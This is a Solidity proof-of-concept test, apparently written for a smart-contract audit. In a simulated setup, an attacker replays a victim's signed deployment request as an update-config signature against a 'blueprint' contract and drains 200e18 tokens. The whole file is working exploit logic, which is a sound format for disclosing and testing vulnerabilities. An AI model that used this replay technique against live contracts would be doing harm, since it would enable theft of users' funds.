// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_232_L01_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xBAD);
        address worker = address(0x1234);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Setup: payment token + costs
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds + approves protocol (normal setup)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Victim signs a deployment request with serverURL = "app.crestal.network"
        bytes32 pid = keccak256("replay-project-l01");
        string memory prop = "base64Proposal";
        string memory url = "app.crestal.network";
        (bytes memory sig, ) = generateSignature(pid, prop, url);

        // Create deployment request using victim's signature
        blueprint.createProjectIDAndDeploymentRequestWithSig(pid, prop, url, sig);
        bytes32 requestID = blueprint.getLatestDeploymentRequestID(victim);

        // Worker picks up the request so status != Issued
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, requestID);

        // Attacker replays the SAME signature as an update-config signature
        // (same DEPLOYMENT_REQUEST_TYPEHASH, same serverURL "app.crestal.network")
        vm.startPrank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, prop, sig);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, prop, sig);
        vm.stopPrank();

        // Victim was drained 200e18 by attacker's replays
        assertEq(mockToken.balanceOf(victim), 800e18, "victim did not lose funds");
    }
}
